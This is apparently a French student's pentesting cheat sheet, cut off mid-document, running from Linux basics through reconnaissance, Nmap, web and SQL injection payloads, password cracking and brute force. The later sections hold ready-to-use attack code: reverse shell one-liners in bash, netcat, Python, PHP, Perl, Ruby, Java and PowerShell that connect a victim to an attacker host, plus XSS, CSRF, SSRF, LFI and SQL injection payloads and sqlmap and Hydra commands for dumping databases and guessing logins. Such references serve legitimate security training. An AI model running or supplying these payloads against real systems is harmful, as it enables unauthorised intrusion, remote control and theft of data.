# Cheat sheet maître : toutes les commandes cybersécurité

> Référence complète, organisée par phase et par catégorie
> Notes personnelles Pierre Menard — Jedha Cybersecurity

---

## Table des matières

1. [Linux fondamental](#linux-fondamental)
2. [Système et processus](#système-et-processus)
3. [Utilisateurs et permissions](#utilisateurs-et-permissions)
4. [Réseau côté Linux](#réseau-côté-linux)
5. [Reconnaissance et OSINT](#reconnaissance-et-osint)
6. [Scan réseau (Nmap et compagnie)](#scan-réseau-nmap)
7. [Exploitation web](#exploitation-web)
8. [Injection SQL](#injection-sql)
9. [Brute force et password cracking](#brute-force-et-password-cracking)
10. [Reverse shells et bind shells](#reverse-shells)
11. [Privilege escalation Linux](#privesc-linux)
12. [Privilege escalation Windows](#privesc-windows)
13. [Active Directory](#active-directory)
14. [Wireless et Wi-Fi](#wireless)
15. [Analyse de fichiers et forensique](#forensique)
16. [Cryptographie](#cryptographie)
17. [Stéganographie](#stéganographie)
18. [Containers et Docker](#containers)
19. [Cloud security](#cloud)
20. [SIEM et threat hunting](#siem)
21. [Email security](#email-security)
22. [Incident response](#incident-response)
23. [Memory forensics](#memory-forensics)
24. [Threat intelligence](#threat-intelligence)
25. [GRC et compliance](#grc)

---

## Linux fondamental

### Navigation

```bash
pwd                          # Affiche le répertoire courant (Print Working Directory)
ls                           # Liste les fichiers du répertoire
ls -la                       # Liste tout (y compris cachés), format long
ls -lah                      # Idem mais tailles human-readable (1K, 234M)
ls -lt                       # Trié par date de modification
cd /chemin                   # Aller à un chemin absolu
cd ..                        # Remonter d'un niveau
cd -                         # Revenir au dernier répertoire
cd ~                         # Aller au home
tree                         # Afficher l'arborescence (si installé)
find / -name "fichier"       # Chercher un fichier par son nom
locate fichier               # Chercher rapidement (utilise une base de données)
which commande               # Trouver l'emplacement d'une commande
whereis commande             # Idem mais plus large (binaires, sources, manuels)
```

### Manipulation de fichiers

```bash
cat fichier                  # Afficher le contenu
less fichier                 # Lire un fichier page par page (q pour quitter)
more fichier                 # Pareil mais plus simple
head -n 20 fichier           # 20 premières lignes
tail -n 20 fichier           # 20 dernières lignes
tail -f fichier              # Suivre le fichier en temps réel (logs)
wc -l fichier                # Compter les lignes
wc -w fichier                # Compter les mots
wc -c fichier                # Compter les caractères
touch fichier                # Créer un fichier vide (ou modifier date)
mkdir dossier                # Créer un dossier
mkdir -p a/b/c               # Créer toute l'arborescence
cp source dest               # Copier
cp -r dossier dest           # Copier récursivement
mv source dest               # Déplacer ou renommer
rm fichier                   # Supprimer (DÉFINITIF !)
rm -rf dossier               # Supprimer récursivement et forcé (DANGER)
ln -s source lien            # Créer un lien symbolique
chmod 755 fichier            # Permissions (rwxr-xr-x)
chown user:group fichier     # Changer le propriétaire
file fichier                 # Identifier le type de fichier
stat fichier                 # Métadonnées détaillées
```

### Recherche et filtrage de texte

```bash
grep "pattern" fichier       # Chercher un pattern
grep -i "pattern" fichier    # Insensible à la casse
grep -r "pattern" dossier    # Récursif dans un dossier
grep -v "pattern" fichier    # Inverse : lignes qui ne contiennent PAS
grep -n "pattern" fichier    # Afficher les numéros de ligne
grep -c "pattern" fichier    # Compter les occurrences
grep -E "regex" fichier      # Regex étendues
grep -A 5 "pattern" fichier  # 5 lignes APRÈS le match
grep -B 5 "pattern" fichier  # 5 lignes AVANT
grep -C 5 "pattern" fichier  # 5 lignes AVANT et APRÈS

sed 's/old/new/' fichier     # Remplacer la 1ère occurrence par ligne
sed 's/old/new/g' fichier    # Remplacer TOUTES les occurrences
sed -i 's/old/new/g' fichier # Modifier le fichier directement (in-place)
sed '5d' fichier             # Supprimer ligne 5
sed '/pattern/d' fichier     # Supprimer les lignes matchant

awk '{print $1}' fichier     # Afficher la 1ère colonne
awk '{print $1,$3}' fichier  # 1ère et 3ème colonnes
awk -F: '{print $1}' /etc/passwd  # Séparateur ":"

sort fichier                 # Trier alphabétiquement
sort -n fichier              # Trier numériquement
sort -r fichier              # Inverse
sort -u fichier              # Unique (dédupliquer)
uniq fichier                 # Dédupliquer les lignes adjacentes
uniq -c fichier              # Avec comptage

cut -d: -f1 /etc/passwd      # Délimiteur ":" et garder champ 1
cut -c1-10 fichier           # Garder colonnes 1 à 10
tr 'a-z' 'A-Z' < fichier     # Convertir minuscules en majuscules
tr -d ' ' < fichier          # Supprimer les espaces
```

### Pipes et redirections

```bash
commande > fichier           # Écrire dans un fichier (écrase)
commande >> fichier          # Ajouter à la fin
commande 2> erreurs.log      # Rediriger les erreurs
commande &> tout.log         # Rediriger stdout ET stderr
commande < fichier           # Lire depuis un fichier
cmd1 | cmd2                  # Pipe : sortie de cmd1 vers cmd2
cmd1 | tee fichier           # Afficher ET sauvegarder
commande &                   # Lancer en arrière-plan
nohup commande &             # Continue même si je me déconnecte
```

### Archives et compression

```bash
tar -czf archive.tar.gz dir  # Créer une archive gzippée
tar -cjf archive.tar.bz2 dir # Avec bzip2 (meilleure compression)
tar -xzf archive.tar.gz      # Extraire un gzip
tar -xjf archive.tar.bz2     # Extraire un bzip2
tar -tvf archive.tar.gz      # Lister sans extraire
zip -r archive.zip dossier   # Créer un zip
unzip archive.zip            # Extraire un zip
gzip fichier                 # Compresser (devient fichier.gz)
gunzip fichier.gz            # Décompresser
```

---

## Système et processus

### Informations système

```bash
uname -a                     # Toutes les infos sur le système
hostname                     # Nom de la machine
hostnamectl                  # Infos détaillées (systemd)
uptime                       # Depuis combien de temps la machine tourne
date                         # Date et heure courante
cal                          # Calendrier
df -h                        # Espace disque (human-readable)
du -sh dossier               # Taille d'un dossier
du -sh * | sort -h           # Taille de tout dans le dossier, triée
free -h                      # Mémoire RAM utilisée
lscpu                        # Infos CPU détaillées
lsblk                        # Disques et partitions
mount                        # Points de montage
lsmod                        # Modules kernel chargés
dmesg                        # Logs du noyau
dmesg | tail                 # Logs récents du noyau
cat /etc/os-release          # Distribution Linux
cat /proc/version            # Version du kernel
```

### Processus

```bash
ps aux                       # Liste tous les processus (format BSD)
ps -ef                       # Idem (format System V)
ps aux | grep nginx          # Trouver un processus spécifique
ps -ef --forest              # Arbre de processus
pstree                       # Arbre de processus visuel
top                          # Moniteur de processus en temps réel
htop                         # Top amélioré (plus joli)
kill PID                     # Terminer un processus (SIGTERM)
kill -9 PID                  # Forcer la fin (SIGKILL)
killall nom                  # Tuer tous les processus par nom
pkill nom                    # Tuer par pattern
nice -n 10 commande          # Lancer avec priorité (-20 à 19)
renice 5 -p PID              # Changer la priorité d'un processus
nohup commande &             # Lancer et déconnecter le terminal
jobs                         # Lister les jobs en arrière-plan
fg %1                        # Ramener job 1 au premier plan
bg %1                        # Reprendre job 1 en arrière-plan
disown %1                    # Détacher du shell parent
```

### Services et systemd

```bash
systemctl status service     # État d'un service
systemctl start service      # Démarrer
systemctl stop service       # Arrêter
systemctl restart service    # Redémarrer
systemctl enable service     # Activer au démarrage
systemctl disable service    # Désactiver au démarrage
systemctl list-units --type=service  # Lister tous les services
journalctl -u service        # Logs d'un service
journalctl -f                # Suivre les logs en temps réel
journalctl --since "1 hour ago"  # Logs récents
journalctl -p err            # Filtrer par niveau d'erreur
service service start        # Méthode SysVinit (legacy)
```

### Tâches planifiées

```bash
crontab -l                   # Lister mes cron jobs
crontab -e                   # Éditer mes cron jobs
crontab -r                   # Supprimer mes cron jobs
sudo crontab -l -u user      # Cron jobs d'un autre utilisateur
ls -la /etc/cron.*           # Cron jobs système
cat /etc/crontab             # Cron système principal
at "10:30"                   # Tâche à exécuter une fois
atq                          # Lister les tâches at
atrm 1                       # Supprimer la tâche at numéro 1
```

Format cron : `minute heure jour mois jour_semaine commande`
```
*/5 * * * * /script.sh       # Toutes les 5 minutes
0 2 * * * /backup.sh         # Tous les jours à 2h
0 0 * * 0 /weekly.sh         # Tous les dimanches à minuit
```

---

## Utilisateurs et permissions

### Gestion des utilisateurs

```bash
whoami                       # Qui je suis
id                           # Mon UID, GID, groupes
who                          # Qui est connecté
w                            # Qui est connecté et fait quoi
last                         # Historique des connexions
lastlog                      # Dernière connexion par utilisateur
su user                      # Devenir un autre utilisateur
sudo commande                # Exécuter en root
sudo -i                      # Devenir root
sudo -u user commande        # Exécuter en tant qu'autre user
useradd nom                  # Créer un utilisateur
adduser nom                  # Idem mais interactif
userdel nom                  # Supprimer un utilisateur
userdel -r nom               # Supprimer et effacer son home
passwd                       # Changer mon mot de passe
passwd user                  # Changer le mot de passe d'un autre
usermod -aG groupe user      # Ajouter user à un groupe
groups user                  # Groupes d'un utilisateur
groupadd nom                 # Créer un groupe
groupdel nom                 # Supprimer un groupe
chage -l user                # Voir les infos d'expiration du mdp
```

### Fichiers clés

```bash
/etc/passwd                  # Liste des utilisateurs (lecture publique !)
/etc/shadow                  # Mots de passe hashés (root only)
/etc/group                   # Liste des groupes
/etc/sudoers                 # Configuration sudo (éditer avec visudo)
/etc/login.defs              # Politiques de mot de passe
~/.ssh/authorized_keys       # Clés SSH autorisées pour se connecter
~/.bash_history              # Historique des commandes
```

### Permissions

Le système Linux utilise un modèle 3x3 :
* Owner (propriétaire), Group, Others
* Read (4), Write (2), Execute (1)

```bash
chmod 755 fichier            # rwxr-xr-x
chmod 644 fichier            # rw-r--r--
chmod 600 fichier            # rw-------
chmod +x script.sh           # Ajouter execute pour tous
chmod u+x script.sh          # Ajouter execute pour owner
chmod g-w fichier            # Enlever write pour group
chmod -R 755 dossier         # Récursif
chown user fichier           # Changer le propriétaire
chown user:group fichier     # Owner et group
chgrp group fichier          # Juste le group
umask                        # Voir mon umask (permissions par défaut)
```

**Bits spéciaux importants :**

```bash
chmod u+s fichier            # SUID : exécute en tant que owner
chmod g+s fichier            # SGID : exécute en tant que group
chmod +t dossier             # Sticky bit : seul owner peut supprimer
find / -perm -4000 2>/dev/null  # Trouver les binaires SUID (PrivEsc !)
find / -perm -2000 2>/dev/null  # Trouver les binaires SGID
find / -perm /4000 -user root  # SUID appartenant à root (vecteur PrivEsc)
```

### Capabilities (Linux moderne)

```bash
getcap /usr/bin/binary       # Voir les capabilities d'un binaire
setcap cap_net_raw+ep file   # Ajouter une capability
capsh --print                # Voir les capabilities du processus courant
getcap -r / 2>/dev/null      # Trouver tous les binaires avec capabilities (PrivEsc)
```

---

## Réseau côté Linux

### Configuration et état

```bash
ifconfig                     # Configuration réseau (legacy)
ip addr show                 # Idem version moderne (ip a en raccourci)
ip a                         # Raccourci
ip route show                # Table de routage
ip r                         # Raccourci
route -n                     # Routage version legacy
hostname -I                  # Mes IPs
ip link show                 # Interfaces réseau
ethtool eth0                 # Infos détaillées sur une interface
iwconfig                     # Configuration wireless (legacy)
iw dev                       # Configuration wireless (moderne)
```

### Connectivité

```bash
ping -c 4 host               # Ping (4 paquets)
ping -i 0.2 host             # Ping rapide (0.2s entre paquets)
traceroute host              # Tracer la route
mtr host                     # Traceroute + ping continu
nslookup domain              # Requête DNS basique
dig domain                   # DNS détaillé
dig domain ANY               # Tous les records
dig +short domain            # Juste l'IP
dig MX domain                # Mail records
dig TXT domain               # TXT records (SPF, DKIM)
dig @8.8.8.8 domain          # Utiliser un serveur DNS spécifique
host domain                  # DNS simple
whois domain                 # Infos sur un domaine
```

### Connexions et écoute

```bash
netstat -tulnp               # Ports en écoute (legacy)
netstat -an                  # Toutes les connexions
ss -tulnp                    # Idem moderne (remplace netstat)
ss -tnp state established    # Connexions établies
lsof -i :80                  # Quel processus utilise le port 80
lsof -i tcp                  # Toutes les connexions TCP
lsof -p PID                  # Fichiers ouverts par un processus
```

### Transfert de fichiers

```bash
scp fichier user@host:/path  # Copier vers une autre machine via SSH
scp -r dossier user@host:/   # Récursif
scp user@host:/path local    # Copier depuis une machine distante
rsync -av source dest        # Sync avancé (préserve les attributs)
rsync -av --delete src dst   # Sync avec suppression des extras
rsync -avz src dst           # Avec compression
wget URL                     # Télécharger
wget -O nom URL              # Renommer le fichier téléchargé
wget --mirror URL            # Miroir du site
curl URL                     # Afficher la réponse
curl -O URL                  # Télécharger
curl -L URL                  # Suivre les redirections
curl -I URL                  # Headers HTTP seulement
curl -X POST URL             # Requête POST
curl -d "data" URL           # Avec données POST
curl -H "Authorization: Bearer TOKEN" URL  # Avec header
nc -lvp 1234                 # Netcat en écoute sur port 1234
nc host 1234                 # Se connecter avec netcat
nc -l 1234 > recu.txt        # Recevoir un fichier
nc host 1234 < envoi.txt     # Envoyer un fichier
```

### SSH

```bash
ssh user@host                # Connexion SSH
ssh -p 2222 user@host        # Port custom
ssh -i clef user@host        # Avec une clé privée
ssh-keygen -t ed25519        # Générer une paire de clés (algorithme moderne)
ssh-keygen -t rsa -b 4096    # Générer du RSA (alternative)
ssh-copy-id user@host        # Copier ma clé sur le serveur
ssh -L 8080:localhost:80 user@host  # Tunneling local (port forwarding)
ssh -R 8080:localhost:80 user@host  # Tunneling distant (reverse)
ssh -D 1080 user@host        # Proxy SOCKS dynamique
ssh -fN -L port user@host    # Tunnel sans shell, en arrière-plan
~/.ssh/config                # Fichier de config SSH
~/.ssh/known_hosts           # Hôtes connus
```

### tcpdump (capture de paquets en CLI)

```bash
tcpdump                      # Capturer sur l'interface par défaut
tcpdump -i eth0              # Sur une interface spécifique
tcpdump -n                   # Pas de résolution DNS (plus rapide)
tcpdump -nn                  # Pas de résolution DNS ni de ports
tcpdump port 80              # Port spécifique
tcpdump host 192.168.1.1     # Host spécifique
tcpdump -w capture.pcap      # Sauver dans un fichier
tcpdump -r capture.pcap      # Lire un pcap
tcpdump -A                   # Voir le payload en ASCII
tcpdump -X                   # Hexa + ASCII
tcpdump 'tcp[tcpflags] & tcp-syn != 0'  # Juste les SYN
tcpdump -c 100               # Capturer 100 paquets et stop
```

### Firewall (iptables et nftables)

```bash
iptables -L                  # Lister les règles
iptables -L -v -n            # Verbose et numérique
iptables -A INPUT -p tcp --dport 22 -j ACCEPT  # Autoriser SSH
iptables -A INPUT -p tcp --dport 80 -j ACCEPT  # Autoriser HTTP
iptables -A INPUT -j DROP    # Bloquer tout le reste (à la fin)
iptables -F                  # Flush (tout effacer)
iptables -P INPUT DROP       # Politique par défaut DROP
iptables-save > rules.txt    # Sauvegarder
iptables-restore < rules.txt # Restaurer

ufw enable                   # Activer UFW (firewall simple Ubuntu)
ufw status                   # État
ufw allow 22                 # Autoriser SSH
ufw deny 23                  # Bloquer telnet
ufw allow from 192.168.1.0/24  # Autoriser un sous-réseau
ufw delete allow 80          # Supprimer une règle
```

---

## Reconnaissance et OSINT

### Recherche de domaines et sous-domaines

```bash
whois example.com            # Infos d'enregistrement du domaine
dig example.com              # Records DNS
dig example.com NS           # Serveurs DNS du domaine
dig example.com MX           # Serveurs mail
dig example.com TXT          # Records TXT (SPF, DKIM, vérifs)
dig axfr @ns1.example.com example.com  # Zone transfer (rare mais critique)

# Énumération de sous-domaines
sublist3r -d example.com     # Outil dédié
amass enum -d example.com    # Amass (très complet)
subfinder -d example.com     # Rapide
assetfinder example.com      # Léger
fierce --domain example.com  # Brute force sous-domaines

# Recherche de sous-domaines via crt.sh (Certificate Transparency)
curl -s "https://crt.sh/?q=%.example.com&output=json" | jq -r '.[].name_value' | sort -u
```

### Recherche d'emails et personnes

```bash
theHarvester -d example.com -b google  # Recherche d'emails
theHarvester -d example.com -b all     # Toutes les sources
hunter.io                              # Service web pour emails entreprises
phoneinfoga scan -n +33612345678       # Recherche sur numéros de téléphone
sherlock username                      # Trouver un username sur 400+ sites
maigret username                       # Alternative à sherlock
holehe email@example.com               # Tester si email inscrit sur des sites
```

### OSINT général

```bash
recon-ng                     # Framework OSINT complet (style msfconsole)
spiderfoot                   # OSINT automatisé (interface web)
maltego                      # OSINT visuel (graphique)
shodan host 1.2.3.4          # Infos sur un IP (Shodan CLI)
shodan search apache         # Chercher des serveurs Apache
shodan count product:nginx   # Compter les serveurs nginx exposés
censys search "service.service_name: http"  # Alternative à Shodan
```

### Wayback Machine et historique

```bash
waybackurls example.com      # URLs archivées
gau example.com              # GetAllUrls (combine plusieurs sources)
```

### Google Dorking (recherche avancée)

```
site:example.com filetype:pdf       # PDFs sur un site
intitle:"index of" site:example.com  # Indexes de fichiers
inurl:admin site:example.com         # Pages admin
"sensitive" filetype:env             # Fichiers .env exposés
ext:sql intext:"INSERT INTO"         # Dumps SQL
```

---

## Scan réseau (Nmap)

### Scans de base

```bash
nmap target                  # Scan basique (top 1000 ports)
nmap 192.168.1.0/24          # Scan d'un sous-réseau
nmap -sn 192.168.1.0/24      # Juste ping (host discovery, pas de ports)
nmap -p 80,443 target        # Ports spécifiques
nmap -p- target              # TOUS les ports (1-65535)
nmap -F target               # Fast scan (top 100 ports)
nmap --top-ports 20 target   # Les 20 ports les plus communs
nmap -p 1-1000 target        # Range de ports
```

### Types de scans

```bash
nmap -sS target              # SYN scan (semi-ouvert, discret) - DEFAULT root
nmap -sT target              # TCP connect (3-way handshake complet)
nmap -sU target              # UDP scan (lent !)
nmap -sV target              # Détection de version des services
nmap -O target               # Détection de l'OS
nmap -A target               # Aggressive : OS + Version + scripts + traceroute
nmap -Pn target              # Skip le ping (utile si firewall bloque ICMP)
nmap -sN target              # NULL scan (pour évader)
nmap -sF target              # FIN scan (pour évader)
nmap -sX target              # XMAS scan (pour évader)
```

### Vitesse et discrétion

```bash
nmap -T0 target              # Paranoid (très lent, très discret)
nmap -T1 target              # Sneaky
nmap -T2 target              # Polite
nmap -T3 target              # Normal (default)
nmap -T4 target              # Aggressive
nmap -T5 target              # Insane (rapide, bruyant)
nmap --max-rate 100 target   # Max 100 paquets/sec
nmap -f target               # Fragmenter les paquets (évasion)
nmap --source-port 53 target # Spoofer le port source
nmap -D RND:10 target        # Decoy : ajouter de faux scanners
```

### Sortie et formats

```bash
nmap -oN scan.txt target     # Format normal
nmap -oX scan.xml target     # Format XML
nmap -oG scan.grep target    # Format greppable
nmap -oA scan target         # Tous les formats
nmap -v target               # Verbose
nmap -vv target              # Très verbose
nmap -d target               # Debug
```

### NSE (Nmap Scripting Engine)

```bash
nmap --script default target          # Scripts par défaut
nmap -sC target                       # Idem (raccourci)
nmap --script vuln target             # Recherche de vulnérabilités
nmap --script exploit target          # Tentatives d'exploitation
nmap --script "smb-*" target          # Tous les scripts SMB
nmap --script smb-enum-shares target  # Énumération de partages SMB
nmap --script http-enum target        # Énum web
nmap --script ssl-enum-ciphers -p 443 target  # Test des ciphers SSL
nmap --script-help "smb-*"            # Aide sur les scripts
ls /usr/share/nmap/scripts/           # Lister tous les scripts dispo
```

### Recettes utiles

```bash
# Découverte complète d'un /24
nmap -sn 192.168.1.0/24

# Énumération complète d'une cible
nmap -p- -sV -sC -A -T4 target

# Scan furtif d'un /24 avec détection d'OS
nmap -sS -O 192.168.1.0/24

# Trouver les serveurs web
nmap -p 80,443,8080,8443 --open 192.168.1.0/24

# Vérifier un firewall
nmap -sA target
```

### Alternatives à Nmap

```bash
masscan -p1-65535 target --rate=10000  # Très rapide pour scanner Internet
rustscan -a target -- -A               # Rapide, basé sur Nmap pour le détail
zmap -p 80 0.0.0.0/0                   # Scan d'Internet entier (puissant !)
unicornscan target                     # Alternative async
```

---

## Exploitation web

### Reconnaissance web

```bash
curl -I https://example.com               # Headers HTTP
curl -L -A "Mozilla/5.0" https://target   # Avec user-agent et follow redirects
curl -s https://target | grep -E "form|input|href"  # Extraire formulaires
whatweb https://target                    # Identifier les technologies
wappalyzer-cli https://target             # Alternative
nikto -h target                           # Scanner de vulnérabilités web classique
nuclei -u target                          # Scanner moderne basé sur templates
nuclei -u target -t cves/                 # Tester les CVEs connues
```

### Énumération de répertoires et fichiers

```bash
# Gobuster (rapide et puissant)
gobuster dir -u target -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u target -w wordlist -x php,html,txt  # Avec extensions
gobuster dir -u target -w wordlist -t 50            # 50 threads
gobuster vhost -u target -w wordlist                # Virtual hosts
gobuster dns -d example.com -w wordlist             # Sous-domaines

# ffuf (très flexible, alternative moderne)
ffuf -u target/FUZZ -w wordlist.txt
ffuf -u target/FUZZ -w wordlist.txt -mc 200,301    # Filtrer par code HTTP
ffuf -u target/FUZZ -w wordlist.txt -fc 404        # Filtrer 404
ffuf -u target/index.php?FUZZ=value -w wordlist    # Fuzzer paramètres
ffuf -u target -w userlist:USER -w passlist:PASS -d "user=USER&pass=PASS" -X POST  # Brute login

# dirb (classique)
dirb https://target

# wfuzz
wfuzz -w wordlist -u target/FUZZ

# dirsearch
dirsearch -u target -e php,html,js
```

### Burp Suite (en ligne de commande)

```bash
# Burp est principalement GUI mais peut être lancé en CLI
burpsuite                    # Lancer Burp
burpsuite --project-file=projet.burp  # Avec un projet

# Configurer le proxy système pour passer par Burp (127.0.0.1:8080)
# curl à travers Burp :
curl --proxy http://127.0.0.1:8080 -k https://target
```

### Tests d'injection (XSS)

Payloads classiques à tester dans les formulaires :

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
javascript:alert(1)
<body onload=alert(1)>
```

### Tests CSRF

```html
<!-- Page externe malveillante -->
<form action="https://target.com/change-password" method="POST">
    <input type="hidden" name="new_password" value="hacked">
</form>
<script>document.forms[0].submit()</script>
```

### Tests SSRF (Server-Side Request Forgery)

```
http://127.0.0.1/admin
http://localhost:6379  (Redis interne)
http://169.254.169.254/latest/meta-data/  (AWS metadata)
file:///etc/passwd
gopher://...
```

### Local File Inclusion (LFI) et path traversal

```
../../../etc/passwd
....//....//....//etc/passwd
/etc/passwd%00
php://filter/convert.base64-encode/resource=index.php
data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==
expect://id
```

---

## Injection SQL

### Tests manuels

Payloads classiques pour détecter une SQLi :

```sql
'                            # Casser la requête
"                            # Casser la requête (string)
1' OR '1'='1                 # Toujours vrai (auth bypass)
1' OR '1'='1' -- -           # Avec commentaire
admin' --                    # Bypass auth
' UNION SELECT NULL--        # Test UNION
1 AND SLEEP(5)               # Time-based blind
1' AND (SELECT 1 FROM users WHERE username='admin' AND substring(password,1,1)='a')-- -  # Blind extraction
```

### sqlmap (l'arme de masse)

```bash
sqlmap -u "https://target/page.php?id=1"             # Scan basique
sqlmap -u "https://target" --data="user=admin&pwd=x" # POST
sqlmap -u target --cookie="PHPSESSID=xxx"            # Avec cookie
sqlmap -u target --random-agent                      # User-agent aléatoire
sqlmap -u target --level=5 --risk=3                  # Maximum agressivité
sqlmap -u target --dbs                               # Lister les bases de données
sqlmap -u target -D dbname --tables                  # Tables d'une DB
sqlmap -u target -D dbname -T users --columns        # Colonnes
sqlmap -u target -D dbname -T users --dump           # Dump complet
sqlmap -u target -D dbname -T users --dump-all       # Tout dumper
sqlmap -u target --os-shell                          # Shell OS si possible
sqlmap -u target --sql-shell                         # SQL shell interactif
sqlmap -u target --proxy=http://127.0.0.1:8080       # Via Burp
sqlmap -r request.txt                                # Lire requête depuis fichier
```

### Types de SQLi à connaître

* **Union-based** : récupère les données via UNION SELECT
* **Error-based** : récupère les données via les messages d'erreur SQL
* **Boolean blind** : oui/non sur conditions SQL
* **Time-based blind** : utilise SLEEP pour exfiltrer bit par bit
* **Stacked queries** : empile plusieurs requêtes

---

## Brute force et password cracking

### Hashcat (le plus rapide, GPU)

```bash
hashcat -m 0 hashes.txt wordlist.txt          # MD5
hashcat -m 100 hashes.txt wordlist.txt        # SHA1
hashcat -m 1400 hashes.txt wordlist.txt       # SHA256
hashcat -m 1800 hashes.txt wordlist.txt       # SHA512 (passwords Linux)
hashcat -m 1000 hashes.txt wordlist.txt       # NTLM (Windows)
hashcat -m 5500 hashes.txt wordlist.txt       # NetNTLMv1
hashcat -m 5600 hashes.txt wordlist.txt       # NetNTLMv2
hashcat -m 13100 hashes.txt wordlist.txt      # Kerberos TGS (Kerberoasting)

# Modes d'attaque
hashcat -a 0 hashes wordlist           # Dictionnaire
hashcat -a 3 hashes ?a?a?a?a?a?a       # Brute force pur
hashcat -a 1 hashes wordlist1 wordlist2  # Combinaison de wordlists
hashcat -a 6 hashes wordlist ?d?d?d    # Dictionnaire + masque
hashcat -a 7 hashes ?d?d?d wordlist    # Masque + dictionnaire

# Masques
?l = lowercase (a-z)
?u = uppercase (A-Z)
?d = digits (0-9)
?s = special characters
?a = all of the above
?b = bytes (0x00-0xff)

# Options utiles
hashcat -O                  # Optimized mode (passwords courts)
hashcat --status            # Voir l'avancement
hashcat --show              # Voir les hashs déjà craqués
hashcat --restore           # Reprendre une session
hashcat -w 3                # Workload élevé
```

### John the Ripper (CPU, plus polyvalent)

```bash
john hashes.txt                          # Auto-détection format
john --format=NT hashes.txt              # Forcer le format NTLM
john --wordlist=rockyou.txt hashes.txt   # Avec wordlist
john --incremental hashes.txt            # Brute force pur
john --rules --wordlist=list hashes.txt  # Avec règles de mutation
john --show hashes.txt                   # Voir les mdp craqués
john --restore                           # Reprendre
john --list=formats                      # Lister les formats

# Extraire des hashs de fichiers
zip2john archive.zip > hash              # Hash d'un ZIP protégé
rar2john archive.rar > hash              # RAR
pdf2john.pl document.pdf > hash          # PDF
ssh2john id_rsa > hash                   # Clé SSH protégée
office2john document.docx > hash         # Document Office
keepass2john database.kdbx > hash        # KeePass
```

### Hydra (brute force réseau)

```bash
hydra -l admin -P passwords.txt ssh://target              # SSH
hydra -L users.txt -P passwords.txt ssh://target          # Multi-users
hydra -l admin -P passwords.txt ftp://target              # FTP
hydra -l admin -P passwords.txt rdp://target              # RDP
hydra -l admin -P passwords.txt mysql://target            # MySQL
hydra -l admin -P passwords.txt -s 8080 http-get://target/admin  # HTTP basic auth
hydra -l admin -P passwords.txt target http-post-form "/login:user=^USER^&pass=^PASS^:Login failed"  # HTTP POST
hydra -L users -P passwords -e nsr target ssh             # Tester aussi vide, login=pwd, et inversé
hydra -t 4 -l admin -P passwords.txt ssh://target         # 4 threads (moins agressif)
```

### Medusa (alternative à Hydra)

```bash
medusa -h target -u admin -P passwords.txt -M ssh
medusa -h target -U users.txt -P passwords.txt -M ftp
medusa -h target -u admin -P passwords.txt -M smbnt
```

### Wordlists indispensables

```bash
/usr/share/wordlists/rockyou.txt              # Classique (14 millions de mdp)
/usr/share/wordlists/dirb/                    # Pour gobuster/ffuf
/usr/share/wordlists/dirbuster/               # Idem
/usr/share/wordlists/wfuzz/                   # Pour wfuzz
/usr/share/seclists/                          # Collection énorme

# Générer des wordlists custom
crunch 8 8 abcdef123 -o wordlist.txt          # 8 chars, alphabet limité
cewl https://target -w wordlist.txt           # Aspirer mots d'un site
cupp -i                                       # Wordlist basée sur infos perso
mentalist                                     # GUI pour générer des wordlists
```

### Hash identification

```bash
hashid hash                  # Identifier le type de hash
hash-identifier              # Idem interactif
```

---

## Reverse shells

### Listener côté attaquant

```bash
nc -lvnp 4444                # Netcat (basique)
nc -lvnp 4444 -e /bin/bash   # Bind shell
rlwrap nc -lvnp 4444         # Avec historique et flèches
pwncat-cs -l 4444            # Pwncat (génial, stabilise auto)

# Metasploit
msfconsole -q
use exploit/multi/handler
set payload linux/x86/meterpreter/reverse_tcp
set LHOST 10.10.10.10
set LPORT 4444
run
```

### Reverse shells classiques (à exécuter sur la victime)

```bash
# Bash
bash -i >& /dev/tcp/IP/PORT 0>&1

# Bash via /dev/udp
bash -i >& /dev/udp/IP/PORT 0>&1

# Netcat (basique)
nc IP PORT -e /bin/bash

# Netcat sans -e (versions modernes)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc IP PORT > /tmp/f

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")'

# PHP
php -r '$sock=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Ruby
ruby -rsocket -e'f=TCPSocket.open("IP",PORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Java
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/IP/PORT;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()

# PowerShell (Windows)
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Stabiliser un reverse shell (Linux)

Une fois que j'ai un shell basique, je le stabilise :

```bash
# Étape 1 : sur la victime
python -c 'import pty; pty.spawn("/bin/bash")'
# ou
python3 -c 'import pty; pty.spawn("/bin/bash")'
# ou
script /dev/null -c bash

# Étape 2 : sur la victime, exporter le terminal
export TERM=xterm

# Étape 3 : Ctrl+Z pour suspendre

# Étape 4 : côté attaquant
stty raw -echo; fg

# Étape 5 : appuyer sur Entrée 2 fois
# Maintenant j'ai un shell complet avec tab completion, flèches, etc.
```

### Générateur tout-en-un

```bash
